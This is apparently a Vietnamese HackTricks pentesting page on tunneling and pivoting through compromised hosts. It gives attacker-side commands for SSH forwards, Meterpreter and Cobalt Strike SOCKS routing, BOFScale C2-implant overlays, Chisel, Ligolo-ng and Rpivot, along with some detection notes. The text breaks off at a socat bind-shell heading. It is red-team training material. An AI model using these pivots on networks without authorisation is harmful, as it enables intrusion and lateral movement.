# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Đường hầm và chuyển tiếp cổng

{{#include ../banners/hacktricks-training.md}}

Để đưa dịch vụ HTTP hoặc TCP cục bộ ra ngoài thông qua một máy chuyển tiếp công khai, xem [đưa các dịch vụ cục bộ lên internet](expose-local-to-the-internet.md). Chương này đề cập đến việc chuyển tiếp và pivot giữa các máy chủ.

## <span class="translation-source-anchor" id="nmap-tip"></span>Mẹo về Nmap

> [!WARNING]
> Hỗ trợ proxy của Nmap chỉ giới hạn ở các kết nối TCP và không ảnh hưởng đến các lần quét ping, cổng hoặc phát hiện hệ điều hành. Khi máy quét nằm sau proxy SOCKS, hãy **tắt tính năng phát hiện máy chủ** (`-Pn`) và dùng **quét kết nối TCP** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Máy chủ -> Máy chủ trung gian -> InternalA -> InternalB**

Lệnh cuối cùng dùng các tùy chọn `-u` và `-i` của Evil-WinRM để xác định tài khoản và máy chủ WinRM; cổng WinRM mặc định là 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH có thể chuyển tiếp các kết nối X11, cổng TCP tùy ý và socket miền Unix qua kênh đã mã hóa.<sup>[[6]](#references)</sup>

Kết nối đồ họa SSH (X)

`-Y` bật chuyển tiếp X11 đáng tin cậy, còn `-C` yêu cầu nén dữ liệu được chuyển tiếp.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Port2Port từ xa

Mở cổng mới trên máy chủ SSH --> Cổng khác

Chuyển tiếp từ xa (`-R`) lắng nghe trên máy chủ SSH và kết nối đến phía cục bộ; địa chỉ bind tường minh quyết định những giao diện nào có thể truy cập trình lắng nghe đó.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Cổng cục bộ --> Máy chủ bị xâm nhập (SSH) --> Third_box:Cổng

Chuyển tiếp cục bộ (`-L`) lắng nghe trên máy khách và kết nối đến đích từ phía máy chủ SSH.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Cổng sang mạng máy chủ (proxychains)

Cổng cục bộ --> Máy chủ bị xâm nhập (SSH) --> Bất kỳ đâu

Chuyển tiếp động (`-D`) tạo một trình lắng nghe SOCKS4/SOCKS5 cục bộ, với các kết nối được mở từ phía máy từ xa.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Nhiều chặng với ProxyJump

`-J`/`ProxyJump` kết nối đến máy đích thông qua một hoặc nhiều máy chủ trung gian, được phân tách bằng dấu phẩy. Các tùy chọn chuyển tiếp vẫn thuộc về kết nối SSH cuối cùng, vì vậy trình lắng nghe SOCKS bên dưới mở kết nối đến các đích từ `internal-target`, chứ không phải từ máy trung gian đầu tiên. Điều này giúp tránh phải đăng nhập vào máy chủ trung gian rồi khởi chạy một ứng dụng SSH thứ hai tại đó.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Các tùy chọn dành riêng cho máy chủ trung gian nên được đặt trong `~/.ssh/config`; cấu hình dòng lệnh dành cho máy đích sẽ không tự động được áp dụng cho các máy chủ trung gian.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Chuyển tiếp cổng ngược

Cách này hữu ích để tạo shell ngược từ các máy chủ nội bộ qua vùng DMZ đến máy của bạn:

Thiết lập `GatewayPorts` trên máy chủ quyết định liệu chuyển tiếp từ xa có thể liên kết với địa chỉ ngoài loopback hay không; giá trị mặc định là `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>Đường hầm VPN

Ví dụ này dùng quyền root để tạo thiết bị đường hầm trên cả hai máy. Máy chủ phải cho phép chuyển tiếp tun và tài khoản được chọn phải có quyền truy cập thiết bị tun; `PermitRootLogin yes` là một cách để sử dụng tài khoản `root` ở đây.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Bật chuyển tiếp ở phía máy chủ

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Thiết lập tuyến đường mới ở phía máy khách

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Bảo mật – Tấn công Terrapin (CVE-2023-48795)**  
> OpenSSH 9.6 đã bổ sung phần mở rộng strict-KEX để chống lại cuộc tấn công vào tính toàn vẹn ở giai đoạn đầu của quá trình truyền tải của Terrapin. Hãy cập nhật cả hai đầu nếu có thể và làm theo hướng dẫn của nhà cung cấp đối với các bản triển khai cũ, thay vì cho rằng chỉ riêng phiên bản đã bảo vệ được kênh được chuyển tiếp.<sup>[[8]](#references)</sup>

## SSHUTTLE

Bạn có thể **tạo đường hầm** qua **ssh** để chuyển toàn bộ **lưu lượng** đến một **mạng con** thông qua một máy chủ.\
Ví dụ: chuyển tiếp toàn bộ lưu lượng đi đến 10.10.10.0/24

`sshuttle` cung cấp khả năng proxy trong suốt qua SSH và hỗ trợ chọn mạng con cũng như lệnh SSH tùy chỉnh như minh họa bên dưới.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Kết nối bằng khóa riêng

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Lệnh `portfwd` của Metasploit hỗ trợ chuyển tiếp cục bộ và từ xa, trong khi mô-đun proxy SOCKS được thiết kế để hoạt động với các tuyến phiên hoặc `autoroute` và theo mặc định lắng nghe trên cổng 1080 trong các ví dụ này.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Cổng cục bộ --> Máy chủ bị xâm nhập (phiên đang hoạt động) --> Third_box:Cổng

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Một cách khác:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Beacon của Cobalt Strike có thể chuyển tiếp các kết nối SOCKS4a/SOCKS5 qua một Beacon; `rportfwd` liên kết trên máy chủ bị xâm nhập, còn `rportfwd_local` khởi tạo kết nối đến đích từ máy khách Cobalt Strike.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>Proxy SOCKS

Mở một cổng trên Team Server ở các giao diện cần định tuyến lưu lượng qua Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> Trong trường hợp này, **cổng được mở trên máy chủ Beacon**, không phải trên Team Server, và lưu lượng được gửi đến Team Server rồi từ đó đến máy chủ: cổng đã chỉ định.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

Tài liệu hướng dẫn chuyển tiếp cổng ngược ghi nhận hành vi sau:<sup>[[14]](#references)</sup>

- Chuyển tiếp cổng ngược của Beacon được thiết kế để **tạo đường hầm lưu lượng đến Team Server, chứ không phải để chuyển tiếp giữa các máy riêng lẻ**.
- Lưu lượng được **tạo đường hầm bên trong lưu lượng C2 của Beacon**, bao gồm cả các liên kết P2P.
- Các cổng cao thường tránh được những hạn chế dành cho cổng đặc quyền, nhưng chính sách của hệ điều hành đích và các trình lắng nghe hiện có vẫn được áp dụng.

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port cục bộ

> [!WARNING]
> Trong trường hợp này, **cổng được mở trên máy chủ Beacon**, không phải trên Team Server, và **lưu lượng được gửi đến ứng dụng Cobalt Strike phía máy khách** (không phải Team Server), rồi từ đó đến máy chủ:cổng đã chỉ định.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Lớp phủ Yggdrasil ở không gian người dùng với yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) tham gia mạng lưới IPv6 được mã hóa của Yggdrasil mà không cần giao diện TUN hay quyền quản trị viên. Nó cung cấp trình lắng nghe SOCKS5 cục bộ cho các kết nối vào lớp phủ và chuyển tiếp TCP theo cả hai chiều.<sup>[[64]](#references)</sup> Một nút trung chuyển phải kết nối được với một máy ngang hàng đã cấu hình, và điểm cuối của người vận hành cũng phải tham gia mạng lưới để kết nối đến địa chỉ lớp phủ của nó.<sup>[[65]](#references)</sup>

Tạo cấu hình và thêm URI của một máy ngang hàng có thể kết nối được vào mục `Peers` của cấu hình, sau đó chọn chế độ trình lắng nghe SOCKS hoặc mở cổng từ xa.<sup>[[64]](#references)[[65]](#references)</sup> Chế độ sau đưa dịch vụ đang gắn với `127.0.0.1:8080` ra cổng `18080` trên địa chỉ Yggdrasil của nút, chứ không phải trên Internet thông thường. Trên một mạng lưới công khai, các nút lớp phủ khác có thể kết nối đến dịch vụ được mở, vì vậy kết nối ngang hàng không phải là ranh giới kiểm soát truy cập.<sup>[[64]](#references)[[66]](#references)</sup> Các lệnh dưới đây là những lần chạy thay thế của cùng một nút.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Một tác tử Go có thể nhúng ngăn xếp không gian người dùng thay vì khởi chạy một tiến trình `yggstack` riêng. ESET đã ghi nhận một cách triển khai tạo danh tính Ed25519 mới mỗi khi khởi động, làm thay đổi địa chỉ IPv6 lớp phủ, đồng thời đặt `NodeInfo` rỗng và bật `NodeInfoPrivacy` để hạn chế siêu dữ liệu nút bị tiết lộ. Nó giao tiếp với một điểm cuối HTTPS bên trong mạng lưới và có thể mở một trình lắng nghe TCP cục bộ thông qua địa chỉ lớp phủ của nó.<sup>[[64]](#references)[[67]](#references)</sup>

Lớp phủ có thể che khuất đích đến cuối cùng khi quan sát lưu lượng đi ra thông thường, nhưng không che được các kết nối ngang hàng hay địa chỉ IP nguồn mà các máy ngang hàng trực tiếp nhìn thấy. Yggdrasil không cung cấp tính ẩn danh.<sup>[[66]](#references)[[67]](#references)</sup> Xem [quyền riêng tư mạng và kết nối ẩn danh](../privacy/network-privacy-and-anonymous-connectivity.md) để hiểu sự khác biệt giữa truyền tải được mã hóa và tính ẩn danh.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: chuyển tiếp TCP trong không gian người dùng không cần tài khoản

Tailcat sử dụng mặt phẳng dữ liệu WireGuard/vượt NAT/DERP của Tailscale mà không dùng mặt phẳng điều khiển của Tailscale. Ứng dụng không cần tài khoản Tailscale hay quyền quản trị viên, đồng thời không cài đặt các tuyến mạng trên máy chủ hoặc thay đổi DNS. Không giống [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) hay [tailnet BOFScale chạy trong tiến trình](#bofscale---cdn-fronted-in-process-tailnet), máy chủ chia sẻ một *địa chỉ tailcat* qua một kênh riêng. Máy khách dùng địa chỉ đó để kết nối tới một cổng do nút từ xa cung cấp.<sup>[[62]](#references)</sup>

Đối với dịch vụ TCP đang lắng nghe trên cổng `4444` của nút từ xa, hãy chạy `serve` tại đó rồi chuyển địa chỉ được in ra cho `forward` trên máy khách. Theo mặc định, lệnh thứ hai liên kết với `127.0.0.1:18080`, vì vậy một tiến trình cục bộ chỉ hỗ trợ các socket TCP thông thường có thể kết nối tới cổng loopback đó, trong khi Tailcat chuyển lưu lượng của nó đến cổng từ xa `4444`.<sup>[[62]](#references)</sup> Các số cổng này không phải là giá trị đặc biệt của Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

Địa chỉ chứa khóa công khai WireGuard của máy chủ và, theo mặc định trong các bản phát hành hiện tại, có cả khóa chia sẻ trước. Hãy xem địa chỉ này như một thông tin xác thực: máy chủ không hạn chế sẽ chấp nhận một peer biết địa chỉ đó. Địa chỉ tạm thời sẽ ngừng hoạt động khi máy chủ thoát. Khóa `default` được lưu khiến lệnh `serve` thông thường dùng lại một địa chỉ ổn định trong các lần chạy sau; vì vậy, hãy kiểm tra thông báo khởi động và giới hạn máy khách bằng `serve --allow` nếu địa chỉ có thể bị lộ.<sup>[[62]](#references)</sup>

Kết nối có thể sử dụng đường truyền UDP trực tiếp hoặc một máy chủ chuyển tiếp DERP. Cách này tránh yêu cầu một miền C2 chuyên dụng, nhưng không làm cho hoạt động mạng biến mất.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale - tailnet chạy trong tiến trình, được CDN trung chuyển

[BOFScale](https://github.com/NetSPI/BOFscale) chạy một lớp phủ Tailscale đã chỉnh sửa bên trong implant C2 Windows mà không cài đặt trình điều khiển TUN hay dịch vụ. Ba thành phần của nó gồm một BOF-PE `c-shared` CGo `tailscaled` bất đồng bộ, một BOF-PE C++ nhỏ giao tiếp với API cục bộ và một cầu nối TCP-sang-SOCKS5 `socksportfwd` bất đồng bộ.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>TS2021 và DERP tương thích với CDN

Tailscale thường dùng các nâng cấp HTTP độc quyền cho kênh điều khiển TS2021 dựa trên Noise và máy chủ chuyển tiếp DERP. BOFScale giữ nguyên các luồng byte đó nhưng truyền chúng qua WebSocket RFC 6455, dùng `Sec-WebSocket-Protocol: ts2021` hoặc `derp`, nhờ vậy một origin Headscale/DERP do người vận hành kiểm soát có thể nằm sau CDN chỉ chấp nhận các nâng cấp WebSocket tiêu chuẩn. Máy khách đã vá thử lại TS2021 qua WebSocket sau lỗi HTTP `500`, thử lại DERP sau lỗi HTTP `426` và khiến trình quay số WebSocket của DERP tuân theo cấu hình proxy của máy chủ; BOF đặt `TS_DEBUG_DERP_WS_CLIENT=1` để bỏ qua lần thử đầu tiên vốn được biết là sẽ thất bại.<sup>[[53]](#references)[[54]](#references)</sup>

CDN và proxy origin phải bảo toàn các nâng cấp WebSocket cho `/ts2021` và `/derp`, chuyển tiếp `/key` dưới dạng HTTP thông thường, đồng thời tắt các thời hạn đọc/ghi nội bộ vì phiên chuyển tiếp có thể duy trì vô thời hạn. Cấu hình Headscale được cung cấp bật `verify_clients`, chỉ công bố bản đồ DERP được nhúng của người vận hành và để trống `derp.urls` nhằm ngăn việc dự phòng sang các máy chủ chuyển tiếp do Tailscale vận hành.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Daemon chạy trong tiến trình và điều khiển qua named pipe

Nếu không có ghi đè, điểm vào BOF khởi chạy `tailscaled` với `-tun=userspace-networking`, `-state mem:` và `-no-logs-no-support`, sau đó tạo một pipe có tên UUID. Ứng dụng chuyển hướng stdout/stderr của Go qua một pipe hệ điều hành đến API đầu ra Beacon, nên toàn bộ daemon và runtime Go vẫn thường trú, nhưng trạng thái và nhật ký không được ghi vào thư mục Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

Máy khách gọn nhẹ mô phỏng API cục bộ HTTP/1.0 của Tailscale thông qua pipe đó. Nó mở pipe với `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` vì lớp `safesocket` của daemon mạo danh ứng dụng khách pipe, gửi `Tailscale-Cap: 125` và ánh xạ API cục bộ tới `up`, `down`, `status`, quảng bá tuyến đường và các thao tác tắt máy.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Đừng dỡ bỏ BOF-PE Go được ánh xạ thủ công sau khi yêu cầu daemon tắt: các goroutine của runtime và bộ thu gom rác có thể tiếp tục thực thi từ vùng nhớ mà trình tải đã bỏ ánh xạ. Chạy `tailscaled` trong một tiến trình dùng một lần và chấm dứt tiến trình đó để dọn dẹp lần cuối.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Chuyển tiếp lưu lượng khởi phát từ máy chủ qua SOCKS5 ở userspace

Các kết nối tailnet đến và các tuyến mạng con được quảng bá hoạt động bên trong ngăn xếp mạng userspace, nhưng các tiến trình thông thường trên máy chủ bị xâm nhập không có tuyến OS vào lớp phủ mạng. Vì vậy, `socksportfwd` lắng nghe trên một cổng TCP hướng về máy nạn nhân, thương lượng SOCKS5 `NO AUTH` với trình lắng nghe `0.0.0.0:1080` của daemon, gửi lệnh `CONNECT` tới đích trong tailnet và chuyển tiếp không đồng bộ dữ liệu theo cả hai chiều. Khi đích là tên MagicDNS, nó dùng `ATYP_DOMAIN`, để `tailscaled` phân giải tên mà không để lộ tên đó cho bộ phân giải của Windows.<sup>[[53]](#references)[[54]](#references)</sup>

Luồng thao tác tối thiểu được trình bày bên dưới; cả nút của người vận hành lẫn implant đều phải sử dụng các tệp nhị phân đã vá vì Tailscale nguyên bản không thể đi qua thiết kế CDN này.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Chuyển tiếp cục bộ có thể tách biệt trình lắng nghe xác thực có vẻ ngoài hợp lệ khỏi công cụ relay: ép một máy xác thực với cổng đang mở trên máy chủ bị xâm nhập, chuyển tiếp qua tailnet đến `ntlmrelayx`, rồi relay tiếp tới AD CS, LDAP, HTTP, SMB hoặc một đích tương thích khác. Xem [Cưỡng ép xác thực NTLM qua WebDAV](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) và [relay ESC8 tới AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) để xem các giai đoạn cụ thể theo từng lỗ hổng; BOFScale chỉ là phương tiện vận chuyển.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Phát hiện

Hãy tìm kiếm tổ hợp dấu hiệu thay vì chỉ dựa vào một chỉ báo yếu: runtime Go trong tiến trình thường không được viết bằng Go, pipe UUID có SDDL quá rộng `D:(A;;GA;;;WD)`, trình lắng nghe SOCKS bất thường `0.0.0.0:1080` và các kết nối TLS WebSocket kéo dài tới địa chỉ CDN. Khi kiểm tra TLS, hãy cảnh báo nếu thấy `Sec-WebSocket-Protocol: derp` hoặc `ts2021` mà tiến trình sở hữu không phải dịch vụ `tailscaled` được ủy quyền. Các quy tắc `bofscale.yar` trong kho mã cung cấp chữ ký bộ nhớ cho cả ba thành phần BOF-PE.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Dự án cung cấp các điểm cuối đường hầm web như `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` và `tunnel.php`; hãy tải lên một điểm cuối được hỗ trợ trước khi khởi chạy proxy cục bộ.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Bạn có thể tải xuống từ trang phát hành của [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel truyền lưu lượng TCP/UDP qua HTTP bằng kết nối được bảo vệ bằng SSH; hãy dùng các bản dựng máy khách/máy chủ tương thích và xác minh cú pháp lệnh của bản phát hành đã chọn.<sup>[[16]](#references)</sup>

### SOCKS

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Chuyển tiếp cổng

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) truyền các kết nối chuyển tiếp tĩnh hoặc động qua WebSocket, HTTP/2 hoặc WebTransport (HTTP/3 trên QUIC). Các bản dựng hiện tại hỗ trợ TCP, UDP, socket Unix, stdio, SOCKS5, proxy HTTP và trình nghe proxy trong suốt của Linux ở cả chế độ chuyển tiếp và đảo ngược.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Điểm trung chuyển SOCKS5 đảo ngược

Chạy máy chủ trên máy của người tấn công và để điểm trung chuyển kết nối ra ngoài bằng `-R`. Theo hướng này, trình nghe SOCKS5 được tạo trên **máy chủ** , trong khi các kết nối được yêu cầu bắt nguồn từ mạng của **máy khách/điểm trung chuyển** .<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Chuyển tiếp tĩnh đảo ngược dùng cùng hướng này. Ví dụ, lệnh sau đưa `10.10.10.20:445`, có thể truy cập từ điểm trung chuyển, ra cổng loopback `8445` trên máy của người tấn công:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Chi tiết về lưu lượng ra ngoài và giao thức truyền tải

- Thêm `-p http://user:pass@proxy:8080` vào máy khách để đi qua proxy HTTP tường minh. Dùng `socks5h://127.0.0.1:1080` trong các ứng dụng như `curl` (hoặc bật DNS qua proxy trong ứng dụng) để tên nội bộ được phân giải ở phía bên kia đường hầm thay vì bị lộ cho trình phân giải cục bộ.<sup>[[52]](#references)</sup>
- `wss://` chọn WebSocket được bảo vệ bằng TLS. Máy khách `https://` chọn HTTP/2, nhưng việc lưu đệm hoặc chuyển đổi sang HTTP/1 bởi proxy ngược/CDN thường làm hỏng luồng hai chiều; khi thử nghiệm chế độ này, hãy để máy chủ wstunnel lộ trực tiếp ra ngoài.<sup>[[52]](#references)</sup>
- `wts://` chọn WebTransport qua QUIC. Khởi chạy máy chủ với `--enable-webtransport` (hoặc URL lắng nghe `wts://`) và cho phép UDP trên cổng lắng nghe. Chế độ này không thể đi qua proxy HTTP `CONNECT` thông thường vì proxy đó truyền tải TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> Dự án thượng nguồn cảnh báo không nên xem chứng chỉ tự ký được tích hợp sẵn là biện pháp bảo vệ quyền riêng tư. Nên dùng chứng chỉ tùy chỉnh hợp lệ cùng với `--tls-verify-certificate` (hoặc mTLS), chỉ giữ các trình nghe proxy trên loopback trừ khi chủ ý cho phép truy cập từ xa, và tạo đường hầm cho các giao thức vốn đã an toàn khi cần bảo mật.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Hướng dẫn bắt đầu nhanh của Ligolo-ng mô tả giao diện TUN trên proxy, việc xác thực dấu vân tay chứng chỉ cho agent và thiết lập tuyến đường cho mạng được tạo đường hầm.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Tạo đường hầm

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Liên kết và lắng nghe trên Agent

Ligolo-ng có thể thêm trình nghe trên agent để chuyển tiếp đến một địa chỉ phía proxy; dải dành riêng `240.0.0.0/4` cũng có thể được định tuyến để truy cập các dịch vụ cục bộ trên agent.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Truy cập các cổng cục bộ của Agent

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot khởi tạo đường hầm đảo ngược từ máy nạn nhân và cung cấp proxy SOCKS4 trên địa chỉ loopback của máy tấn công; tệp README cũng hướng dẫn thông tin đăng nhập proxy NTLM và các tùy chọn hash.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Trung chuyển qua **proxy NTLM**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat kết hợp các loại địa chỉ như `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` và `PROXY`; các ví dụ bên dưới kết hợp những điểm cuối được tài liệu mô tả.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Shell liên kết

```bash
